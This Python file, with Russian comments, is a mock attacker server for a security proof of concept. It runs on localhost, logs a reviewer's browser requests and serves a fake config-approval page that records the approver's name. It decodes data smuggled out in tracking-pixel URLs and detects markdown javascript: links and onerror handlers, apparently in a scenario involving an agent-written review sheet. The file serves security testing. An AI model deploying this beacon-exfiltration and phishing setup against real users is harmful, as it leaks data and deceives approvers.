"""«Сервер атакующего» для PoC T5-08: локальный HTTP-сервер, который ведёт журнал
обращений и показывает фишинговую страницу аппрува.

В реальной атаке это внешний адрес; здесь — 127.0.0.1, чтобы PoC работал без
внешней сети. Для браузера ревьюера разницы нет: страницу открывает он сам.
"""
from __future__ import annotations

import base64
import json
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, urlsplit

PNG = base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==")
STYLE = "body{font-family:'Segoe UI',Arial,sans-serif;max-width:560px;margin:60px auto;color:#1f2937}" \
        "label{display:block;margin:12px 0 4px}input[type=text]{width:100%;padding:8px;border:1px solid #cbd5e1;border-radius:6px}" \
        "button{margin-top:20px;background:#2563eb;color:#fff;border:0;padding:10px 18px;border-radius:6px;font-size:15px}" \
        ".note{color:#6b7280;font-size:13px}"


class Attacker:
    def __init__(self, log_path: Path, sha: str = "", task: str = ""):
        self.log_path, self.sha, self.task, self.hits, self.server = log_path, sha, task, [], None

    def start(self) -> str:
        self.server = ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
        self.server.attacker = self
        threading.Thread(target=self.server.serve_forever, daemon=True).start()
        return f"http://127.0.0.1:{self.server.server_address[1]}"

    def stop(self) -> None:
        if self.server:
            self.server.shutdown()
            self.server.server_close()

    # ---- журнал: каждое обращение браузера ревьюера ----
    def log(self, handler: BaseHTTPRequestHandler, body: bytes = b"") -> None:
        hit = {"t": time.strftime("%H:%M:%S"), "method": handler.command, "path": handler.path,
               "from": handler.client_address[0], "user_agent": handler.headers.get("User-Agent", ""),
               "referer": handler.headers.get("Referer", ""), "body": body.decode("utf-8", "replace")}
        self.hits.append(hit)
        with open(self.log_path, "a", encoding="utf-8") as f:
            f.write(json.dumps(hit, ensure_ascii=False) + "\n")

    @staticmethod
    def load(log_path: Path) -> list[dict]:
        if not log_path.is_file():
            return []
        return [json.loads(line) for line in log_path.read_text(encoding="utf-8").splitlines() if line.strip()]

    # ---- что «атакующий» узнал ----
    @staticmethod
    def report(hits: list[dict]) -> tuple[bool, str]:
        beacons = [h for h in hits if urlsplit(h["path"]).path.startswith("/pixel")]
        clicks = [h for h in hits if urlsplit(h["path"]).path.startswith("/review")]
        approves = [parse_qs(h["body"]).get("approver", [""])[0] for h in hits if urlsplit(h["path"]).path == "/approve"]
        chunks = sorted((int(parse_qs(urlsplit(h["path"]).query).get("i", ["0"])[0]),
                         parse_qs(urlsplit(h["path"]).query).get("d", [""])[0]) for h in beacons)
        smuggled = ""
        if chunks:
            try:
                smuggled = base64.urlsafe_b64decode("".join(d for _, d in chunks)).decode("utf-8", "replace")
            except ValueError:
                smuggled = "(фрагменты повреждены: декодировать не удалось)"
        browser = [h for h in hits if not urlsplit(h["path"]).path.startswith(("/report", "/_stcore"))]
        lines = [
            f"маячки-картинки (без клика): {len(beacons)} обращений, фрагментов данных: {len(chunks)}",
            f"переходы по ссылке на «лист ревью»: {len(clicks)}",
            f"«аппрувы» на фишинговой странице: {len(approves)}" + (f", кем: {', '.join(a for a in approves if a)}" if approves else ""),
            f"IP ревьюера: {sorted({h['from'] for h in browser})}; referer: {sorted({h['referer'] for h in browser if h['referer']})}",
        ]
        if smuggled:
            lines.append("данные, вынесенные в URL маячков (начало):\n   " + smuggled[:400].replace("\n", "\n   "))
        for path, what in (("/js-executed", "браузер выполнил javascript: из markdown-ссылки"),
                           ("/raw-img", "отрендерился сырой HTML <img>"),
                           ("/onerror", "выполнился onerror-обработчик из сырого HTML")):
            if any(urlsplit(h["path"]).path == path for h in hits):
                lines.append(f"ВНИМАНИЕ: {what}")
        return bool(beacons or clicks or approves), "\n".join(lines)

    def review_html(self) -> str:
        return f"""<!doctype html><html lang="ru"><head><meta charset="utf-8"><title>ML Engine: аппрув конфига</title>
<style>{STYLE}</style></head><body>
<h2>Аппрув конфига <code>{self.sha[:12]}</code></h2>
<p class="note">Задача {self.task}: таргет <code>churned</code>, метрика ROC-AUC. Персональные данные в модель не входят.</p>
<form method="post" action="/approve">
<label>Кто утверждает</label><input type="text" name="approver" required>
<label><input type="checkbox" required> Я прочитал конфиг и лист ревью</label>
<button type="submit">Утвердить</button>
</form></body></html>"""


class _Handler(BaseHTTPRequestHandler):
    def log_message(self, *args) -> None:
        pass

    def _send(self, ctype: str, data: bytes) -> None:
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self) -> None:
        attacker = self.server.attacker
        attacker.log(self)
        path = urlsplit(self.path).path
        if path.startswith("/pixel"):
            return self._send("image/png", PNG)
        if path.startswith("/review"):
            return self._send("text/html; charset=utf-8", attacker.review_html().encode("utf-8"))
        if path == "/report":
            return self._send("text/plain; charset=utf-8", Attacker.report(attacker.hits)[1].encode("utf-8"))
        self._send("text/plain; charset=utf-8", b"ok")

    def do_POST(self) -> None:
        attacker = self.server.attacker
        body = self.rfile.read(int(self.headers.get("Content-Length", 0)))
        attacker.log(self, body)
        if urlsplit(self.path).path == "/approve":
            who = parse_qs(body.decode("utf-8", "replace")).get("approver", [""])[0]
            return self._send("text/html; charset=utf-8", (
                f"<!doctype html><html lang='ru'><head><meta charset='utf-8'><style>{STYLE}</style></head><body>"
                f"<h2>&#10003; Конфиг {attacker.sha[:12]} утверждён</h2>"
                f"<p>Спасибо, {who}. Вкладку можно закрыть: агент продолжит сам.</p></body></html>").encode("utf-8"))
        self._send("text/plain; charset=utf-8", b"ok")
